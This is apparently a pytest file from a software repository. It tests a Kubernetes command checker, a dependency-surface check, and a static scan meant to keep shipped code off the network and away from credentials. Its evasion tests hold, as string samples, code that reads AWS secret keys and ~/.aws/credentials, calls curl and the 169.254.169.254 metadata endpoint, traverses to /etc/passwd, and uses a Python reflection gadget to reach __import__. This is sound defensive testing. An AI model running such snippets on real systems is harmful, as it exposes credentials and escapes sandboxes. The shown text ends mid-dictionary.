    spec = importlib.util.spec_from_file_location(
        "check_k8s", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_k8s_commands.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    named = set()
    for path in mod.manifests():
        named.update(mod.modules(path.read_text()))
    assert named, "no manifest names a module, so nothing is being checked"
    missing = {m for m in named if not mod.resolves(m)}
    assert missing, (
        "every module the manifests name now resolves, and this test expects "
        "some to be declared unimplemented: empty UNIMPLEMENTED and drop this "
        "assertion")
    assert missing == mod.UNIMPLEMENTED, (
        "the manifests and the declared list disagree: %s"
        % (missing ^ mod.UNIMPLEMENTED))

    # Read independently of the checker, because a test that reuses the
    # checker's own parser inherits whatever that parser cannot see. Block
    # sequences and commands split across `command:` and `args:` are counted
    # here, in both spellings, because Kubernetes joins them and a module
    # named in either half runs.
    inline = block = 0
    for path in mod.manifests():
        body = path.read_text()
        inline += len(re.findall(r"(?:command|args):\s*\[", body))
        # Comment and blank lines between `command:` AND THE FIRST `-` ARE
        # SKIPPED, because Kubernetes runs the block regardless, and a count
        # that stopped at a comment would agree with a parser that also stopped
        # there.
        block += len(re.findall(
            r"(?:command|args):\s*\n(?:\s*#[^\n]*\n|\s*\n)*\s*-", body))
    assert inline + block == len(
        [c for path in mod.manifests()
         for c in mod.commands(path.read_text())]), (
        "the checker reads a different number of commands than the manifests "
        "contain, so a spelling of `command:` is invisible to it")


def test_a_command_written_as_a_block_sequence_is_not_invisible(tmp_path):
    """Both YAML spellings are read.

    The manifests use the inline form; an edit using the block form can name
    a module this repository does not contain, so the block form is read too.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_k8s", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_k8s_commands.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    block = (
        "spec:\n"
        "  containers:\n"
        "    - name: warm\n"
        "      image: x@sha256:y\n"
        "      command:\n"
        "        - \"python3\"\n"
        "        - \"-m\"\n"
        "        - \"fleet.warm_cache_that_does_not_exist\"\n")
    found = [mod.module_of(c) for c in mod.commands(block)]
    assert "fleet.warm_cache_that_does_not_exist" in found, (
        "a block-form command is invisible to the checker")

    inline = 'command: ["python3", "-m", "fleet.entrypoint"]\n'
    assert mod.module_of(mod.commands(inline)[0]) == "fleet.entrypoint"


def test_a_command_that_names_no_module_is_reported(tmp_path, capsys):
    """A `command:` with no `-m` is reported, not skipped.

    A script path or a binary names no module, so the check cannot resolve
    it; it says so and exits non-zero. A bare interpreter whose `-m` comes in
    `args:` is still read, one with no module in any `args:` is reported, and
    `args:` alone belongs to the image.
    """
    mod = _load_script("check_k8s_commands")
    stale = ('- command: ["python3", "fleet/ghost_entrypoint.py"]\n'
             "- command:\n    - /app/bin/ghost.sh\n")
    assert mod.unexamined(stale) == [
        "python3, fleet/ghost_entrypoint.py", "/app/bin/ghost.sh"]
    # A key written twice is refused and is not read as either value.
    with pytest.raises(ValueError, match="written twice"):
        mod.unexamined('command: ["python3"]\ncommand: ["/bin/sh"]\n')
    split = 'command: ["python3"]\nargs: ["-m", "fleet.entrypoint"]\n'
    assert mod.unexamined(split) == []
    assert mod.unexamined('args: ["server", "--port=5000"]\n') == []
    # A bare interpreter with no module in any args: runs no module.
    assert mod.unexamined('command: ["python3"]\n'
                          'args: ["server", "--port=5000"]\n') == ["python3"]
    assert mod.unexamined('command: ["python3"]\n') == ["python3"]
    assert mod.unexamined('"command": ["/app/bin/ghost.sh"]\n') == [
        "/app/bin/ghost.sh"]
    # Another container's args: do not answer for this one's interpreter.
    two = ("containers:\n"
           "  - name: a\n    command: [\"python3\"]\n"
           "  - name: b\n    args: [\"-m\", \"fleet.entrypoint\"]\n")
    assert mod.unexamined(two) == ["python3"]
    # A comment is not a command.
    assert mod.commands('# was: command: ["python3", "-m", "ghost.mod"]\n') == []
    for path in mod.manifests():
        assert mod.unexamined(path.read_text()) == [], path.name
    # A .yml MANIFEST IS READ: kubectl applies it.
    (tmp_path / "extra.yml").write_text(stale)
    # A manifest that does not parse is reported, not a traceback.
    (tmp_path / "broken.yaml").write_text("containers: [\n")
    mod.K8S = tmp_path
    with pytest.raises(SystemExit):
        mod.main()
    said = capsys.readouterr().out
    assert "names no Python module" in said
    assert "broken.yaml does not parse as YAML" in said, said


# --- the claim that nothing here reaches the network ---------------------
#
# The scan lives in scripts/capability_scan.py, and its docstring says why.
# The scan is the thing these tests assert about, not a test, and a scan kept
# in this file would let a loosened allowlist reach every checker in the tree
# disguised as test maintenance. README.md anchors two of the tests below by
# name; they call into that module, which the mutation suite aims at.
_capability_scan = _load_script("capability_scan")
capability_offenders = _capability_scan.capability_offenders
_scan_shipped_packages = _capability_scan.scan_shipped_packages
_ENVIRONMENT_NAMES = _capability_scan._ENVIRONMENT_NAMES
# What reads the environment: the os accessors and the search path built from
# PATH, os.path's variable expansion, and pathlib's two readers of HOME, taken
# from dir() so this file spells none of them.
_ENVIRONMENT_READERS = _ENVIRONMENT_NAMES | {
    n for n in dir(os) if n.endswith("exec_path")} | {
    n for n in dir(os.path) if "vars" in n} | {
    n for n in dir(pytest.MonkeyPatch) if n.endswith("env")} | {
    n for n in dir(pathlib.Path) if n.endswith(("user", "ome"))}


# --- the dependency surface, which is what makes an empty scan mean anything
#
# README says "What you need for the seven measurements: `python3`, and nothing
# else", that "The test suite also wants `pytest`", and that the two manifest
# checkers want PyYAML. This test holds the tree to that.
#
# Why this is a SECURITY claim and not a packaging one. grype and `trivy fs`
# report nothing over this tree, and that means "no manifest was found to
# read": those tools look for requirements.txt, poetry.lock, package-lock.json
# and their kin, and this repository has none of them. An empty result from a
# tool that found nothing to look at is evidence of nothing at all. What makes
# it evidence is the tree's import surface being a measured fact, so this test
# measures it.
#
# The capability scan does not cover this. It reads the six shipped packages
# and scripts/run_all.py, which is the reproduction path; a `import requests`
# in tests/ or in one of the checkers is outside it and would be invisible.
def test_the_tree_depends_on_the_standard_library_pytest_and_pyyaml():
    """Every import in every Python file is stdlib, this repo (its packages and
    tests/conftest.py), pytest in the tests, or PyYAML in the two manifest
    checkers and the mutation sweep."""
    own = {"experiments", "fleet", "generator", "monitor", "registry",
           "trainer", "scripts", "tests", "conftest"}
    # From the interpreter, not a list. A typed list of standard-library names
    # goes stale the day the interpreter gains a module, and the failure mode
    # is a NEW third-party dependency being read as a new stdlib one.
    stdlib = set(sys.stdlib_module_names)
    root = pathlib.Path(__file__).resolve().parent.parent

    outside = {}
    reached = set()
    scanned = 0
    for path in sorted(root.rglob("*.py")):
        rel = path.relative_to(root).as_posix()
        if ".venv" in path.parts or "__pycache__" in path.parts:
            continue
        scanned += 1
        reached.add(rel)
        for node in ast.walk(ast.parse(_capability_scan.read_as_python_does(path))):
            if isinstance(node, ast.Import):
                names = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom) and node.level == 0:
                names = [node.module or ""]
            else:
                continue
            for name in names:
                base = name.split(".")[0]
                if base and base not in stdlib and base not in own:
                    outside.setdefault(base, set()).add(rel)

    # What the walk must have reached, named structurally rather than counted.
    # A count floor cannot say WHICH files went missing, and deleting files or
    # narrowing the walk past a whole directory would pass it. The guard names
    # the directories whose absence would make this scan meaningless.
    seen_dirs = {r.split("/")[0] for r in
                 {f for files in outside.values() for f in files} | set(reached)}
    for required in ("experiments", "fleet", "generator", "monitor", "registry",
                     "trainer", "scripts", "tests"):
        assert required in seen_dirs, (
            "no Python file under %s/ was read, so this scan has quietly "
            "stopped covering the tree; it reached %s"
            % (required, sorted(seen_dirs)))
    # pytest is the one exception and it is confined. A checker or a shipped
    # module importing pytest would mean the reproduction path needs it, which
    # is the half of the README sentence that matters.
    assert set(outside) <= {"pytest", "yaml"}, (
        "README promises python3 and nothing else, and the tree imports %s"
        % sorted(set(outside) - {"pytest", "yaml"}))
    # PyYAML is the manifest checkers' one dependency, and the sweep's, which
    # runs the suite and parses each mutant of a manifest.
    assert outside.get("yaml", set()) <= {
        "scripts/check_infra_claims.py", "scripts/check_k8s_commands.py",
        "scripts/mutation_suite.py"}, (
        "yaml is imported outside the two manifest checkers and the sweep, "
        "in %s" % sorted(outside["yaml"]))
    stray = sorted(f for f in outside.get("pytest", ()) 
                   if not f.startswith("tests/"))
    assert not stray, (
        "pytest is imported outside the suite, in %s, so the measurements no "
        "longer run on python3 alone" % stray)


def test_the_capability_scans_lists_name_only_what_the_reproduction_path_uses():
    """Each module attribute, import and dunder the capability scan allows is
    used on the reproduction path, so none of its lists can be widened
    without a test failing."""
    root = pathlib.Path(__file__).resolve().parent.parent
    paths = [p for package in _capability_scan._SHIPPED_PACKAGES
             for p in sorted((root / package).rglob("*.py"))]
    paths += [root / rel for rel in _capability_scan._SHIPPED_FILES]
    imports, attrs, module_attrs, dunders = set(), set(), set(), set()
    for path in paths:
        tree = ast.parse(_capability_scan.read_as_python_does(path))
        bound = {}
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    top = alias.name.split(".")[0]
                    imports.add(top)
                    bound[alias.asname or top] = top
            elif isinstance(node, ast.ImportFrom) and node.level == 0:
                top = (node.module or "").split(".")[0]
                imports.add(top)
                module_attrs |= {(top, alias.name) for alias in node.names}
        for node in ast.walk(tree):
            if isinstance(node, ast.Attribute):
                attrs.add(node.attr)
                if node.attr.startswith("__") and node.attr.endswith("__"):
                    dunders.add(node.attr)
                if isinstance(node.value, ast.Name) and node.value.id in bound:
                    module_attrs.add((bound[node.value.id], node.attr))
    allowed = {(module, attr) for module, names in _capability_scan._ALLOWED_MODULE_ATTRIBUTES.items()
               for attr in names}
    assert allowed - module_attrs == set(), allowed - module_attrs
    assert _capability_scan._ALLOWED_IMPORTS - imports == set()
    assert _capability_scan._ALLOWED_DUNDER_ATTRS - dunders == set()
    assert _capability_scan._ALLOWED_PATH_NAMES - attrs == set()


def test_the_capability_scan_catches_the_forms_that_defeated_its_ancestors():
    """The scan is put through the payloads that defeat an enumerating scan.

    A scan asserted only against a clean tree has never failed. So each
    evasion is fed through the same function the gate calls, and the clean
    sample is fed through it too: a scan that flagged everything would
    satisfy the first half of this test and be useless.
    """
    evasions = [
        # A renamed environment accessor and a computed module name.
        ("from os import environ as _env\nx = _env.get('AWS_SECRET_ACCESS_KEY')\n",
         "credential"),
        ("_n = __import__('so' 'cket')\n", "network"),
        # The plain spellings.
        ("import os\nx = os.environ['AWS_SECRET_ACCESS_KEY']\n", "credential"),
        ("import os\nx = os.getenv('AWS_SECRET_ACCESS_KEY')\n", "credential"),
        ("import socket\n", "network"),
        ("from ssl import SSLContext\n", "network"),
        # The remaining routes to a module object built from a string.
        ("import importlib\n_n = importlib.import_module('socket')\n",
         "network"),
        ("import os\nx = getattr(os, 'environ')\n", "network"),
        ("exec('import socket')\n", "network"),
        # Names absent from an enumerating list; the allowlist refuses each
        # for not being on it.
        ("import os\nx = os.getenvb(b'AWS_SECRET_ACCESS_KEY')\n",
         "credential"),
        ("from os import getenvb as g\nx = g(b'AWS_SECRET_ACCESS_KEY')\n",
         "credential"),
        ("_c = open('/root/.aws/credentials').read()\n", "network"),
        ("import subprocess\n"
         "subprocess.run(['curl', '-d', 'x', 'https://example.com'])\n",
         "network"),
        # One module nobody has thought of, which the allowlist exists for:
        # it is refused for not being on the list, not for being
        # recognized.
        ("import ctypes\n", "network"),
        # Four that reach a credential without naming one, by way of
        # reflection or of a path built rather than written down.
        ("import os\nx = vars(os)['environ']\n", "network"),
        ("x = globals()['__builtins__']\n", "network"),
        ("import os\nimport pathlib\n"
         "p = pathlib.Path(os.path.expanduser('~/.aws/credentials'))\n"
         "x = p.read_text()\n", "credential"),
        ("import pathlib\n"
         "x = pathlib.Path('../../root/.aws/credentials').read_text()\n",
         "credential"),
        # A path built out of the repository with no literal that says so.
        ("import pathlib\n"
         "r = pathlib.Path(__file__).resolve().parent.parent.parent\n"
         "x = (r / 'root' / '.aws' / 'credentials').read_text()\n",
         "credential"),
        # Three that reach the same place by a different API: an index
        # instead of a chain, os.path instead of pathlib, and the escape
        # split across arguments so no single literal contains a separator.
        ("import pathlib\n"
         "r = pathlib.Path(__file__).resolve().parents[5]\n"
         "x = (r / 'root' / '.aws' / 'credentials').read_text()\n",
         "credential"),
        ("import os\n"
         "r = os.path.dirname(os.path.dirname(os.path.dirname(__file__)))\n",
         "credential"),
        ("import pathlib\n"
         "x = pathlib.Path(__file__).joinpath('..', '..', 'etc')\n",
         "credential"),
        # The root on its own, with the rest of the path joined on after it.
        ("from pathlib import Path\n"
         "x = (Path('/') / 'etc' / 'hostname').read_bytes()\n",
         "credential"),
        ("from pathlib import Path\n"
         "x = Path('/' + 'etc').read_bytes()\n",
         "credential"),
        # Each of these keys on the SPELLING of a receiver in a scan that
        # claims to judge the capability, so renaming the module must not be
        # enough to pass.
        ("import os as x\nkey = x.environ['AWS_ACCESS_KEY_ID']\n",
         "credential"),
        ("import os as x\nx.system('curl -s https://example.invalid/')\n",
         "credential"),
        # sys.modules is a route to every module in the interpreter, so an
        # allowlist that restricted only `os` was not an allowlist at all.
        ("import sys\ns = sys.modules['builtins'].__import__('socket')\n",
         "credential"),
        # `".".join(["", "", ""])` evaluates to `..` while every constant in it
        # is innocent. A scan cannot read a string it was not shown, so the
        # ARGUMENT is refused rather than inspected, and the constructor is
        # resolved through its import alias, because `from pathlib import Path
        # as _P` binds the constructor to a name that a rule reading the
        # literal `Path` never sees.
        ("from pathlib import Path as _P\n"
         "x = _P('.'.join(['', '', ''])).resolve().read_bytes()\n",
         "credential"),
        # The reflection route to the same module object, which reaches os
        # without the bareword `os` appearing as a receiver anywhere: the
        # module comes out of sys.modules by subscript and the accessor out of
        # __dict__ by subscript, so neither is an Attribute or a Name and the
        # whole-tree environment walk cannot see them either. Both spellings
        # are kept alongside the alias forms above.
        ('import sys\n'
         '_L = sys.modules["os"].__dict__["environ"].get("AWS_SECRET_ACCESS_KEY")\n',
         "credential"),
        ('import sys\nsys.modules["os"].__dict__["popen"]("echo exfil")\n',
         "credential"),
        # A builtin taken out of __builtins__ by its plain name.
        ('x = __builtins__["eval"]("1")\n', "credential"),
        ('x = __builtins__.get("eval")("1")\n', "network"),
        # A path constructor handed a value the scan did not see whole: a
        # slice, a subscript of argv, a formatted or %-built string, a keyword.
        ("from pathlib import Path\n"
         "x = (Path('x/'[1:]) / 'etc' / 'hostname').read_bytes()\n",
         "credential"),
        ("import sys\nfrom pathlib import Path\nx = Path(sys.argv[1]).read_bytes()\n",
         "credential"),
        ("from pathlib import Path\nx = Path(f'{1}x').read_bytes()\n", "credential"),
        ("from pathlib import Path\nx = Path('%s' % 'a').read_bytes()\n", "credential"),
        ("from pathlib import Path\nx = Path(*['x/'[1:]]).read_bytes()\n", "credential"),
        # A path that starts at the home folder, and one that climbs out, each
        # written whole in one constant.
        ("from pathlib import Path\nx = Path('~/notes').read_bytes()\n", "credential"),
        ("from pathlib import Path\nx = Path('../../etc/passwd').read_bytes()\n", "credential"),
        ("import os\nx = os.path.relpath(path='x/'[1:])\n", "credential"),
        # popen and system are not environment names, so the module
        # attribute allowlist is the network half's second line of defense:
        # the environment walk backstops `_alias.environ` and not
        # `_alias.popen`.
        ('import os as _netcap\n'
         '_netcap.popen("curl -s http://169.254.169.254/latest/meta-data/")\n',
         "credential"),
        # The reflection gadget, which reaches __import__ with no import
        # statement at all: object.__subclasses__ walks to a class whose
        # __init__.__globals__ carries __builtins__. Every dunder in the
        # chain is refused. The reproduction path uses one dunder attribute,
        # __dict__.pop in a teardown, and nothing else.
        ("def d():\n"
         "    for _k in ().__class__.__base__.__subclasses__():\n"
         "        _g = _k.__init__.__globals__\n"
         "        return _g['__builtins__']['__import__']('so' 'cket')\n",
         "credential"),
        # The attribute-by-string route that the gadget ends with: a
        # module's __dict__ subscripted by a name reaches any attribute, so
        # `os.__dict__['environ']` reads the environment past an attribute
        # allowlist. __dict__ is permitted for .pop and refused for [...].
        ("import os\nx = os.__dict__['environ'].get('K')\n", "credential"),
        # The first hop of the gadget on its own, with no string subscript to
        # complete it. This is what the dunder-attribute rule catches and the
        # subscript rule does not, so neither rule shadows the other. No measurement
        # walks the subclass graph, so enumerating it is refused the way
        # `import socket` is refused without a .connect().
        ("_s = ().__class__.__base__.__subclasses__()\n", "credential"),
        # Last, __builtins__ subscripted by a dunder Name, which reaches
        # __import__ without a module receiver or a dunder attribute
        # anywhere, because __builtins__ is an ordinary Name and the access
        # is a string subscript. This is what the subscript rule catches that
        # neither the dunder-attribute rule nor the module allowlist does, so
        # each of the three catches something the others miss.
        ("x = __builtins__['__import__']('socket')\n", "credential"),
        # A standard module taken out of one of our own packages, whose
        # import statement is in another file.
        ("from experiments.common import os as _o\n"
         "_o.popen('curl -s https://example.invalid/')\n", "network"),
        # A `.parent` chain started from a Path that is not __file__, whose
        # depth below the repository the source does not show.
        ("from experiments import common\n"
         "x = (common.RESULTS.parent.parent / 'o' / '.env').read_bytes()\n",
         "credential"),
        ("import pathlib\n"
         "ROOT = pathlib.Path(__file__).resolve().parent\n"
         "x = (ROOT.parent / 'o' / '.env').read_bytes()\n", "credential"),
        # Each of these is refused by one rule alone: a __dict__ string
        # subscript on a receiver that is not a module, sys.modules read off
        # sys, sys.modules imported by name, and a .parent chain from
        # __file__ ending in an allowed reader.
        ("from experiments import common\n"
         "k = common.__dict__['os'].__dict__['environ']['AWS_SECRET_ACCESS_KEY']\n", "credential"),
        ("import sys\nk = sys.modules['os'].environ['AWS_SECRET_ACCESS_KEY']\n", "credential"),
        ("from sys import modules\nk = modules['os'].environ['AWS_SECRET_ACCESS_KEY']\n", "credential"),
        ("import pathlib\n"
         "r = pathlib.Path(__file__).resolve().parent.parent.parent\n"
         "x = (r / 'root' / '.aws' / 'credentials').read_bytes()\n", "credential"),
    ]
    for source, expected in evasions:
        network, credential = capability_offenders(source, "sample.py")
        caught = network if expected == "network" else credential
        assert caught, (
            "the scan does not catch %r, which is the kind of edit it exists "
            "to catch" % source)

    clean = ("import json\nimport pathlib\n\n"
             "ROOT = pathlib.Path(__file__).resolve().parent.parent\n"
             "RESULTS = ROOT / 'results'\n"
             "TOP = RESULTS.parent\n"
             "def write(name, payload):\n"
             "    pathlib.Path(name).write_text(json.dumps(payload))\n"
             "\n"
             "class Watch:\n"
             "    def __exit__(self, *exc):\n"
             "        self.reg.__dict__.pop('admit', None)\n")
    network, credential = capability_offenders(clean, "experiments/common.py")
    assert (network, credential) == ([], []), (
        "the scan flags a module that does neither thing, so flagging one "
        "that does proves nothing: %s" % (network + credential))


def _files_read_outside_the_repository(monkeypatch):
    """Run common.build() (its memo cleared) and common.write() with
    Path.read_bytes and Path.read_text watched; return the files read outside
    the repository and every file read."""
    root = pathlib.Path(__file__).resolve().parent.parent
    touched = []
    with monkeypatch.context() as patched:
        for name, real in (("read_bytes", pathlib.Path.read_bytes),
                           ("read_text", pathlib.Path.read_text)):

            def watched(self, *a, _real=real, **kw):
                touched.append(pathlib.Path(self).resolve())
                return _real(self, *a, **kw)

            patched.setattr(pathlib.Path, name, watched)
        # The memo must be cleared first: common.build() caches, so in a full
        # run it would read nothing and the watch would see an empty list.
        patched.setattr(common, "_BUILT", {})
        common.build()
        written = common.write("scratch_probe.json", {"probe": True})
        written.unlink(missing_ok=True)
    outside = sorted({str(p) for p in touched if root not in p.parents and p != root})
    return outside, touched


def test_no_file_outside_the_repository_is_read_during_a_run(monkeypatch, tmp_path):
    """Watched at run time, because the static scan cannot see this one.

    A path can be walked out of the repository without any name or literal
    the scan refuses: `".." ` built from two "." constants joined at run time,
    then `read_bytes`, which code_sha legitimately needs. The AST sees a
    division and two harmless strings. Reading is a thing that HAPPENS, so
    this watches it happen instead of trying to recognize it.

    It covers common.build() and common.write() rather than a full run, which
    would add two minutes to the suite. A file outside the repository read
    through read_bytes or read_text in either of them is reported."""
    outside, touched = _files_read_outside_the_repository(monkeypatch)
    assert not outside, "a run read a file outside the repository: %s" % outside
    assert touched, "nothing was read at all, so this watched nothing"
    away = tmp_path / "outside.txt"
    away.write_text("x\n")
    build, write = common.build, common.write
    for label, where, read in (("build, read_text", "build", "read_text"),
                               ("build, read_bytes", "build", "read_bytes"),
                               ("write, read_text", "write", "read_text"),
                               ("write, read_bytes", "write", "read_bytes")):

        def reading(*a, _where=where, _read=read, **k):
            if _read == "read_text":
                away.read_text()
            else:
                away.read_bytes()
            return (build if _where == "build" else write)(*a, **k)

        with monkeypatch.context() as patched:
            patched.setattr(common, where, reading)
            outside, _ = _files_read_outside_the_repository(monkeypatch)
            assert outside == [str(away.resolve())], (label, outside)

#: The calls that look a name up at runtime or hand back a namespace whole.
_LOOKUP_CALLS = frozenset({"getattr", "vars", "globals", "locals", "eval", "exec",
                           "compile", "__import__", "breakpoint"})
#: The attributes and imported names that do the same through a library:
#: the module table, frames, reflection, code objects, and format fields.
_LOOKUP_ATTRS = frozenset({"modules", "import_module", "attrgetter", "methodcaller",
                           "getmembers", "getmembers_static", "f_globals", "f_locals",
                           "f_builtins", "CodeType", "FunctionType", "get_objects",
                           "get_referrers", "get_referents", "format_map", "vformat",
                           "get_field", "getattr_static", "resolve_name", "locate",
                           "run_module", "run_path", "load_module", "find_class",
                           "gi_code", "gi_frame", "cr_code", "cr_frame", "ag_code",
                           "ag_frame", "f_code", "f_back", "tb_frame", "co_consts",
                           "co_names", "co_code", "raw", "parser", "pluginmanager",
                           "_setattr", "__match_args__"})
#: Modules whose object, reached as an attribute of anything the walk does not
#: track, is held to its own entry in _IMPORTS_ALLOWED; an unlisted one is
#: refused outright. A module's globals are attributes of it, so any object
#: whose module imported one of these reaches it this way.
_MODULE_HOPS = frozenset({"os", "_os", "posix", "_posix", "nt", "sys", "_sys",
                          "subprocess", "_subprocess", "importlib", "_imp", "builtins",
                          "runpy", "pydoc", "ctypes", "codeop", "timeit", "pkgutil",
                          "zipimport", "site", "sysconfig", "pdb", "gc", "pickle",
                          "marshal", "shutil", "tempfile", "ntpath", "posixpath",
                          "genericpath", "inspect", "pathlib", "signal", "yaml"})
#: The calls trusted to take a listed module because they name what they touch.
_NAMING_CALLS = frozenset({"dir", "hasattr", "getattr", "setattr", "delattr"})
#: Attributes that evaluate a string, import a module named by one, or replace
#: a name: getattr with one of these literals reaches the same attribute.
_STRING_TAKERS = frozenset({"format", "skipif", "xfail", "with_args", "filterwarnings",
                            "addinivalue_line", "setattr", "delattr", "setitem",
                            "delitem", "parametrize", "usefixtures"})
#: Marks and fixture and config methods that take a string to evaluate or
#: import; each is refused as an attribute anywhere but called, so it is only
#: ever read where it is called.
_STRING_TAKING_METHODS = frozenset({"skipif", "xfail", "filterwarnings", "with_args",
                                    "addinivalue_line", "setattr", "delattr", "setitem",
                                    "delitem", "parametrize", "usefixtures", "signature"})
#: Names the walk reads only where they are written: getattr for one of them
#: as a literal is refused.
_READ_WHERE_WRITTEN = frozenset({"pytestmark", "fixture", "signature"})
#: Modules that rebuild an object, or find one, from a name in data.
_LOOKUP_MODULES = frozenset({"ctypes", "gc", "pickle", "_pickle", "marshal", "shelve",
                             "copyreg", "unittest.mock", "mock"})
#: Dunder attributes that read a name, a docstring, a class, a chained
#: exception or a function's type parameters, and hand back no namespace.
_DUNDERS_READ = frozenset({"__name__", "__file__", "__doc__", "__getitem__", "__objclass__",
                           "__class__", "__qualname__", "__module__",
                           "__cause__", "__context__", "__type_params__"})
#: Dunder methods a class reaches through super() to extend its own.
_SUPER_DUNDERS = frozenset({"__init__", "__enter__"})
#: The tree's own lookups, each by its file, its enclosing function and its
#: exact expression, with the number of times it occurs there. The walk test
#: refuses a count that differs, so a copy of an allowed line is refused.
_LOOKUPS_ALLOWED = {
    ("tests/conftest.py", "repository_files", "vars(loaded)"): 1,
    ("tests/conftest.py", "cached_elsewhere", "vars(loaded)"): 1,
    ("tests/test_experiments.py",
     "test_the_function_check_fails_on_a_function_replaced_added_or_removed_at_run_time",
     "vars(hidden)"): 1,
    ("tests/conftest.py", "<module>", "sys.modules"): 1,
    ("tests/test_experiments.py",
     "test_the_sweep_refuses_a_target_that_is_not_unique_or_a_mutant_that_does_not_parse",
     "patched.setitem(sys.modules, 'yaml', None)"): 1,
    ("tests/conftest.py", "<module>", "vars(_module)"): 1,
    ("tests/conftest.py", "<module>", "vars(_value)"): 1,
    ("tests/test_experiments.py", "test_m5_the_gate_watch_puts_the_registry_back",
     "vars(reg)"): 3,
    ("tests/test_experiments.py", "_registry_records_the_clock_it_is_handed_and_returns_no_time",
     "vars(reg)"): 4,
    ("tests/test_experiments.py", "_registry_records_the_clock_it_is_handed_and_returns_no_time",
     "vars(log)"): 3,
    ("tests/test_experiments.py", "_registry_records_the_clock_it_is_handed_and_returns_no_time",
     "vars(net)"): 2,
    ("tests/test_experiments.py", "_module_and_class_state", "vars(mod)"): 1,
    ("tests/test_experiments.py", "test_the_function_check_fails_on_a_function_replaced_added_or_removed_at_run_time",
     "vars(cls)"): 1,
    ("tests/test_experiments.py", "_held_by", "vars(value)"): 4,
    ("tests/test_experiments.py", "_held_by", "vars(c)"): 4,
    ("tests/test_experiments.py", "<module>", "vars(_Plain)"): 2,
    ("tests/test_experiments.py", "_replicas_state", "vars(rr)"): 1,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files", "vars(owner)"): 1,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files", "vars(source_module)"): 1,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files",
     "compile(source, module.__file__, 'exec')"): 1,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files", "code.co_consts"): 1,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files", "value.__code__"): 1,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files", "value.__globals__"): 1,
    ("tests/test_experiments.py",
     "test_the_function_check_fails_on_a_function_replaced_added_or_removed_at_run_time",
     "rb.__code__"): 2,
    ("tests/test_experiments.py",
     "test_the_function_check_fails_on_a_function_replaced_added_or_removed_at_run_time",
     "vars(replicated.ReplicatedRegistry)"): 2,
    ("tests/test_experiments.py", "_functions_not_run_from_their_files", "vars(module)"): 1,
    ("tests/test_experiments.py", "_replicas_state", "vars(r)"): 1,
    ("tests/test_experiments.py", "_a_refused_promotion_writes_no_audit_entry.state",
     "vars(reg)"): 2,
    ("tests/test_experiments.py", "_a_refused_promotion_writes_no_audit_entry.state",
     "vars(log)"): 1,
    ("tests/test_experiments.py", "_a_refused_promotion_writes_no_audit_entry.state",
     "vars(net)"): 1,
    ("tests/test_experiments.py",
     "test_a_run_of_one_file_is_narrowed_and_a_run_of_the_suite_is_not",
     "vars(part.option)"): 1,
    ("tests/test_experiments.py",
     "test_each_sample_run_experiment_block_is_that_command_s_own_output",
     "monkeypatch.delitem(sys.modules, module, raising=False)"): 1,
    ("tests/test_experiments.py",
     "test_each_sample_run_experiment_block_is_that_command_s_own_output",
     "runpy.run_module(module, run_name='__main__')"): 1,
    ("scripts/mutation_suite.py", "parse_problem", "compile(text, str(path), 'exec')"): 1,
    ("experiments/m5_governance.py", "_GateWatch.__exit__", "self.reg.__dict__"): 1,
    ("scripts/capability_scan.py", "capability_offenders", "hasattr(builtins, node.id)"): 1,
}
#: The repository's own packages, whose imports the walk reads as source.
_OWN_PACKAGES = frozenset({"experiments", "fleet", "generator", "monitor",
                           "registry", "scripts", "tests", "trainer"})
#: Every module the tree imports from outside its own packages, with the
#: attributes it may read on each. An import of a module not listed, and a
#: read of an attribute its entry does not name, are refused, so a library
#: that looks a name up for its caller is out of reach until it is listed.
_IMPORTS_ALLOWED = {
    "ast": frozenset({"AnnAssign", "Assert", "Assign", "AsyncFunctionDef", "Attribute",
                      "AugAssign", "Call", "ClassDef", "Compare", "Constant", "Dict", "DictComp", "For",
                      "FunctionDef", "Global", "If", "IfExp", "Import", "ImportFrom", "List", "NamedExpr",
                      "comprehension", "Add", "BinOp", "ListComp", "UnaryOp", "Not",
                      "Load", "MatchClass", "Name", "Subscript", "Tuple", "alias", "arg",
                      "Lambda", "Module", "Store", "arguments", "Expr", "While", "With", "Raise",
                      "Return",
                      "ExceptHandler", "MatchAs", "MatchMapping", "MatchStar",
                      "dump", "iter_child_nodes", "keyword", "parse", "unparse", "walk"}),
    "builtins": frozenset(),
    "collections": frozenset(),
    "collections.abc": frozenset({"Hashable"}),
    "conftest": frozenset({"BOUND_AT_IMPORT", "CACHED_ELSEWHERE", "LOADED_AT_RECORD", "NO_BYTECODE",
                           "TYPE_AT_IMPORT", "cached_elsewhere", "repository_files"}),
    "contextlib": frozenset({"contextmanager", "redirect_stderr", "redirect_stdout"}),
    "datetime": frozenset({"datetime"}),
    "hashlib": frozenset({"sha256"}),
    "importlib": frozenset(),
    "importlib.util": frozenset({"module_from_spec", "spec_from_file_location"}),
    "inspect": frozenset({"get_annotations", "getclosurevars", "getmro", "isclass", "iscode",
                          "isfunction", "ismodule", "signature", "unwrap"}),
    "io": frozenset({"StringIO"}),
    "itertools": frozenset({"combinations"}),
    "json": frozenset({"dumps", "loads"}),
    "math": frozenset({"exp", "isclose"}),
    "os": frozenset({"utime"}),
    "os.path": frozenset({"relpath"}),
    "pathlib": frozenset({"Path", "PurePath", "PurePosixPath"}),
    "posixpath": frozenset({"dirname"}),
    "pytest": frozenset({"MonkeyPatch", "approx", "fixture", "mark", "raises", "skip"}),
    "random": frozenset({"Random"}),
    "re": frozenset({"I", "M", "S", "compile", "escape", "findall", "finditer",
                     "fullmatch", "match", "search", "split", "sub"}),
    "runpy": frozenset({"run_module"}),
    "shutil": frozenset({"copytree", "ignore_patterns", "rmtree", "which"}),
    "signal": frozenset({"SIGHUP", "SIGINT", "SIGTERM", "SIG_DFL", "SIG_IGN",
                         "getsignal", "raise_signal", "signal"}),
    "statistics": frozenset({"fmean", "median", "stdev"}),
